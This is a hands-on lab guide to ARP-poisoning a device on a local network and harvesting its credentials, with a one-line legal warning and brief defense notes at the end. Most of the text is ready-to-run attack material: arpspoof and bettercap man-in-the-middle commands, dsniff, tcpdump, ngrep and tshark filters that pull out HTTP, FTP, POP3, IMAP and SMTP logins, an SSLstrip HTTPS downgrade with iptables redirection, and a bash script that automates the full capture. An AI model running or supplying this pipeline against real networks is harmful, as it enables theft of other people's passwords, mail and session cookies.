# ARP Poisoning + Credential Harvesting — Full Lab

## Overview

A complete pipeline: ARP spoof a target on your network → intercept all traffic → extract credentials from unencrypted protocols (HTTP, FTP, Telnet, POP3/IMAP, SMTP).

**WARNING: Run this against your OWN devices only. Intercepting others' traffic is illegal.**

---

## 1. Attack Pipeline

```
Target ←→ Your Laptop (MITM) ←→ Router ←→ Internet
                ↓
       Capture & Extract:
    HTTP GET/POST, FTP USER/PASS,
    Telnet, POP3, IMAP, SMTP AUTH
```

---

## 2. Setup

### Install tools

```bash
sudo apt install -y dsniff tcpdump ngrep
```

(dsniff provides: `arpspoof`, `dsniff`, `dnsspoof`, `urlsnarf`, `mailsnarf`)

### Enable IP forwarding

```bash
echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward
```

### Find targets

```bash
# Discover live hosts
nmap -sn 192.168.1.0/24

# Note:
# ROUTER = gateway (e.g., 192.168.1.1)
# TARGET = test device (e.g., 192.168.1.10)

# Find router IP
ip route | grep default | awk '{print $3}'

# Find interface name
ip route | grep default | awk '{print $5}'
```

---

## 3. ARP Spoof — Route Traffic Through You

### arpspoof (from dsniff package)

```bash
# Tell target "I am the router"
sudo arpspoof -i eth0 -t 192.168.1.10 192.168.1.1 &

# Tell router "I am the target"
sudo arpspoof -i eth0 -t 192.168.1.1 192.168.1.10 &
```

### Verify spoof is working

```bash
# On the TARGET device:
arp -a | grep $(ip route | grep default | awk '{print $3}')
# The MAC shown should be YOUR laptop's MAC, not the actual router

# On your laptop, confirm traffic is flowing through:
sudo tcpdump -i eth0 host 192.168.1.10 -c 5 -n
```

---

## 4. Automatic Credential Harvesting with dsniff

```bash
# dsniff automatically extracts and displays credentials from all protocols
sudo dsniff -i eth0
```

`dsniff` extracts credentials from (without any configuration):
- **HTTP** — POST form data (usernames, passwords)
- **FTP** — USER and PASS commands
- **Telnet** — login credentials
- **POP3** — USER and PASS (email passwords)
- **IMAP** — LOGIN credentials
- **SMTP** — AUTH LOGIN credentials
- **NNTP** — AUTHINFO USER/PASS
- **IRC** — NICK/PASS

### Save dsniff output to file

```bash
sudo dsniff -i eth0 -w dsniff-output.txt 2>&1 | tee credentials.txt
```

### Verify: trigger a credential capture

```bash
# On target machine, FTP to a test server with fake creds:
ftp -n 192.168.1.100 <<EOF
user testuser fakepassword
bye
EOF

# dsniff on attacker should show: testuser:fakepassword
```

---

## 5. Manual Credential Extraction with tcpdump

### HTTP POST (login forms)

```bash
sudo tcpdump -i eth0 host 192.168.1.10 and port 80 -A | \
  grep -iE "(user|pass|login|auth|credential)" --line-buffered
```

### HTTP headers (cookies, auth)

```bash
sudo tcpdump -i eth0 host 192.168.1.10 and port 80 -A | \
  grep -i "cookie:" --line-buffered
```

### FTP credentials

```bash
# FTP uses separate control (21) and data ports — capture control:
sudo tcpdump -i eth0 host 192.168.1.10 and port 21 -A

# Output will show lines like:
# USER jdoe
# PASS s3cret123
```

### POP3 (email retrieval)

```bash
sudo tcpdump -i eth0 host 192.168.1.10 and port 110 -A

# Shows: USER username, PASS password
```

### IMAP

```bash
sudo tcpdump -i eth0 host 192.168.1.10 and port 143 -A

# Shows: a001 LOGIN username password
```

### Telnet (every keystroke)

```bash
sudo tcpdump -i eth0 host 192.168.1.10 and port 23 -X
```

### SMTP (outgoing mail auth)

```bash
sudo tcpdump -i eth0 host 192.168.1.10 and port 25 -A | \
  grep -iE "(AUTH LOGIN|AUTH PLAIN)"
```

---

## 6. ngrep — Network Grep

### Install

```bash
sudo apt install -y ngrep
```

### Search for credentials

```bash
# Match on password-related keywords
sudo ngrep -i "password|passwd|login|user|auth" -d eth0 port 80 and host 192.168.1.10

# Print raw packets matching "USER" on any port
sudo ngrep -i "USER" -d eth0 host 192.168.1.10

# Show full packet payloads with -W byline
sudo ngrep -i "password" -d eth0 -W byline port 80 and host 192.168.1.10
```

---

## 7. SSLstrip — Downgrade HTTPS to HTTP

Some sites redirect HTTP → HTTPS. SSLstrip intercepts the redirect and keeps the connection as HTTP.

### Install

```bash
sudo apt install -y sslstrip
```

### Run the downgrade attack

```bash
# Enable forwarding
echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward

# Redirect HTTP traffic to sslstrip
sudo iptables -t nat -A PREROUTING -p tcp --dport 80 -j REDIRECT --to-port 10000

# Start ARP spoof
sudo arpspoof -i eth0 -t 192.168.1.10 192.168.1.1 &
sudo arpspoof -i eth0 -t 192.168.1.1 192.168.1.10 &

# Start sslstrip logging
sudo sslstrip -l 10000 -w sslstrip.log

# Watch captured credentials
tail -f sslstrip.log
```

### Verify

```bash
# On target, browse to a site that redirects HTTP → HTTPS (non-HSTS)
# Check sslstrip.log for captured form data and cookies
```

**HSTS sites** (Google, banks, GitHub, etc.) are immune — the browser refuses HTTP.

### Cleanup

```bash
sudo killall arpspoof sslstrip
sudo iptables -t nat -F
```

---

## 8. Post-Capture Analysis with tshark

### Extract from a pcap file

```bash
# All HTTP POST requests with credentials
tshark -r capture.pcap -Y "http.request.method == POST" \
  -T fields -e http.host -e http.request.uri -e http.file_data

# FTP usernames
tshark -r capture.pcap -Y "ftp.request.command == USER" \
  -T fields -e ftp.request.arg

# FTP passwords
tshark -r capture.pcap -Y "ftp.request.command == PASS" \
  -T fields -e ftp.request.arg

# POP3 login
tshark -r capture.pcap -Y "pop.request.command == USER || pop.request.command == PASS" \
  -T fields -e pop.request.command -e pop.request.arg

# All TCP streams containing "password"
tshark -r capture.pcap -Y "tcp.payload contains 70:61:73:73:77:6f:72:64" -x
```

### Extract transferred files

```bash
sudo apt install -y foremost
foremost -t all -i capture.pcap -o extracted-files
ls extracted-files/
```

---

## 9. Bettercap — Full Credential Harvesting Pipeline

```bash
sudo bettercap -eval "
  set arp.spoof.targets 192.168.1.10
  set net.sniff.verbose true
  set net.sniff.local true
  set net.sniff.output credentials.pcap
  net.sniff on
  arp.spoof on
"
```

### Add HTTP/HTTPS proxy for deeper inspection

```bash
sudo bettercap -eval "
  set arp.spoof.targets 192.168.1.10
  arp.spoof on
  set http.proxy.port 8080
  set http.proxy.sslstrip true
  http.proxy on
  https.proxy on
  net.sniff on
"
```

---

## 10. Automation Script

```bash
#!/bin/bash
# ARP Poisoning + Credential Harvesting Lab

INTERFACE=$(ip route | grep default | awk '{print $5}')
ROUTER=$(ip route | grep default | awk '{print $3}')
TARGET=$1

if [ -z "$TARGET" ]; then
    echo "Usage: $0 <TARGET_IP>"
    echo "Router: $ROUTER | Interface: $INTERFACE"
    nmap -sn "${ROUTER%.*}.0/24" 2>/dev/null | grep "Nmap scan"
    exit 1
fi

echo "[*] Target: $TARGET | Router: $ROUTER | Interface: $INTERFACE"
echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward > /dev/null

sudo arpspoof -i "$INTERFACE" -t "$TARGET" "$ROUTER" > /dev/null 2>&1 &
PID1=$!
sudo arpspoof -i "$INTERFACE" -t "$ROUTER" "$TARGET" > /dev/null 2>&1 &
PID2=$!

sudo dsniff -i "$INTERFACE" > dsniff-credentials.txt 2>&1 &
PID3=$!

sudo tcpdump -i "$INTERFACE" host "$TARGET" -w capture.pcap > /dev/null 2>&1 &
PID4=$!

echo "[*] Running. dsniff output → dsniff-credentials.txt"
echo "[*] Press Enter to stop..."
read

sudo kill $PID1 $PID2 $PID3 $PID4 2>/dev/null
sudo iptables -t nat -F 2>/dev/null
echo 0 | sudo tee /proc/sys/net/ipv4/ip_forward > /dev/null
echo "[+] Cleaned up. Check: dsniff-credentials.txt, capture.pcap"
```

---

## Defense Notes

- **HTTPS everywhere** protects content but metadata (SNI, IP, timing) is visible
- **HSTS preloading** prevents SSLstrip entirely
- **VPN/Tor** encrypts all traffic, defeating ARP spoofing at the content level
- **Static ARP entries** on critical machines: `arp -s <IP> <MAC>`
- **ARP monitoring** with `arpwatch` or `Snort` detects anomalies
- **Network segmentation** — don't put sensitive services on the same broadcast domain as untrusted endpoints
- **Wi-Fi enterprise (802.1X)** separates users at Layer 2, preventing ARP spoofing between clients
